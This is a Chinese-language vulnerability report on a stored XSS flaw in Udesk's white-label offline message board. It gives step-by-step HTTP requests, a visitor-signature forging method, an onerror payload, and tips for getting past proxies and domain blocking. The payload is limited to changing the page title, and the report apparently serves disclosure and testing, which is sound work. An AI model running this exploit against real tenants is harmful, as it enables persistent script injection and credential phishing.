# Udesk 白标客服「离线留言」type=rich 正文零转义 → 存储型 HTML/JS 注入

## 一句话结论
`POST /cs/im/client/im/message_board_save` 对 `msg_type=rich` 的 `data.content` **零转义落库**；
访客端 legacy `/im_client/` 的离线留言视图把该字符串直接交给渲染器（前端 `Zt()` 的 `case "rich"` 明确
跳过转义），所以任意自签访客身份的人都能持久化任意 HTML/JS 到自己的留言记录，在页面打开时执行。
同载荷 `type=text` 会被转义为字面文本 —— 这是 rich 分支专属缺陷。

- 与 KB#30649 的关系：同根因（rich 分支不转义），但入口与渲染视图不同。
  - #30649：`/cs/im/client/im/pre_sessions/msg` + `/im_client/chat.html`（在线 IM）
  - 本条：`/cs/im/client/im/message_board_save` + `/im_client/` 离线留言视图（无在线客服时可用）

## 前置条件
1. 任意自控访客身份：`web_token` 可为任意邮箱，`signature = UPPER(SHA1("nonce=<32随机>&timestamp=<毫秒>&web_token=<web_token>&<共享盐>"))`。
   共享盐硬编码在白标前端 bundle（换租户必须重新从前端取，不可套用别家盐）。
2. 目标租户 IM 域可达：`<tenant>.s2.udesk.cn` / `<tenant>.udeskglobal.com`；
   被出口按域名拦时用「任意可解析域名 + `Host: <tenant>.s2.udesk.cn`」或 `curl --resolve`。
3. 租户当前无在线客服（`agent_available=false`）时自然走离线留言视图，无需选择坐席。
4. 必须直连：`requests trust_env=False` / `curl --noproxy '*'`，否则常被中间代理制造 TLS EOF 假阴性。

## 复现步骤

### 1) 自签访客身份
```http
POST /cs/im/client/im_user HTTP/2
Host: <TENANT_HOST>
Content-Type: application/x-www-form-urlencoded

web_plugin_id=<PLUGIN_ID>&company_code=<CODE>&web_token=<EMAIL>&nonce=<32hex>&timestamp=<ms>
&signature=<SHA1_UPPER>&device_type=web&ud_check_cookie=true&ud_check_ws=true&language=en
&uid=<UID>&name=<NAME>
```
```json
200 {"role":"customer","im_user":{"user_id":<uid>,"access_token":"<tok>", ...}}
```

### 2) 基线
```http
GET /cs/im/client/im/message_board?web_plugin_id=<PLUGIN_ID>&session_key=&access_token=<tok>&user_id=<uid>
```
```json
{"code":6005,"code_message":"未找到留言记录"}
```

### 3) 写入 rich 留言
```http
POST /cs/im/client/im/message_board_save HTTP/2
Host: <TENANT_HOST>
Content-Type: application/x-www-form-urlencoded

web_plugin_id=<PLUGIN_ID>&message_id=<uuid>&msg_type=rich&session_key=&menu_id=&group_id=&agent_id=
&extra={"type":"menu_leave"}&access_token=<tok>&user_id=<uid>&company_code=<CODE>
&content={"type":"rich","data":{"content":"<b id=\"<mark>\">MK</b><img src=x onerror=\"document.title='<mark>'\"> [SECURITY TEST <mark>]"}}
```
```json
200 {"code":1000,"message":"success"}
```
注意 `content` 是**一个 JSON 字符串**：外层 `type=rich`，内层 `data.content` 才是 HTML。

### 4) 回读证明服务端零实体化
```http
GET /cs/im/client/im/message_board?web_plugin_id=<PLUGIN_ID>&session_key=&access_token=<tok>&user_id=<uid>
```
```json
200 {"code":1000,"data":{"customer_id":<uid>,"leave_messages":[
  {"content":"{\"data\":{\"content\":\"<b id=\\\"<mark>\\\">..<img src=x onerror=...>..\"},\"type\":\"rich\"}", ...}]}}
```
若这里看到实体化后的 `&lt;img`，则该目标已修复，判阴性。

### 5) 浏览器渲染（同一 web_token 身份打开）
```text
GET /im_client/?web_plugin_id=<PLUGIN_ID>&web_token=<EMAIL>&nonce=<新随机>&timestamp=<新ms>
    &signature=<新签名>&language=en-us&uid=<UID>&name=<NAME>
```
期望：
```
document.title            == "<mark>"          // onerror 执行
getElementById("<mark>")  == true              // outerHTML = <b id="<mark>">MK</b>
document.querySelectorAll('img[src="x"]').length == 1
```
**阴性对照**：同页再发一条同载荷但 `msg_type=text` 的留言 →
`negNode=false`、`negLiteralText=true`、`innerText` 出现字面 `<b id="...T">`。
对照成立说明 text 分支转义在位，缺陷确在 rich 分支。

## 静态根因
前端 `main.<hash>.js`：
- `Zt()` 的 `switch (type)` 中 `case "rich"` 把转义开关置为 false（`s=!1`），只有 `default` 分支才做实体转义；
- `Wn()` 读取 `message_board` 响应，把 `leave_messages[].content` `JSON.parse()` 后原样交给
  `jt({type:n.type, msg:n.data.content})` 渲染。

## 判据汇总（缺一不成立）
1. `im_user` 200 且下发 `access_token` + `user_id`（同一次配对）；
2. `message_board_save` 返回 `code=1000`；
3. 回读 `leave_messages[].content` 含未转义 `<img src=x onerror=…>` 与 `"type":"rich"`；
4. 浏览器 `document.title` 被改写、`getElementById` 命中、`img[src=x]` ≥1；
5. `type=text` 对照被转义（排除「整体裸拼」误判）。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| `im_user` 400 / 签名错 | nonce/timestamp/web_token 必须与参与计算的值逐字一致；timestamp 用毫秒；SHA1 需 `.upper()` |
| save 返回 9007/9008 | `access_token` 与 `user_id` 不是同一 `im_user` 配对 |
| 回读 `code=6005` | `session_key` 必须为空、`msg_type` 必须为 `rich` |
| 页面不执行 | 打开 `/im_client/` 用了别的 `web_token`（看不到自己的留言）；或复用了旧 nonce/signature |
| 全部 502 / TLS EOF | 走了系统代理，改直连 |

## 影响与边界
- 影响面：客服窗/留言视图内伪造 UI、凭据钓鱼；访客端与主站跨源 iframe，读不到主站 token Cookie，故不构成主站会话窃取。
- 该接口无删除能力，测试务必带 `[SECURITY TEST <mark>]`，payload 只写 `document.title`、零外发、不触真实客户留言。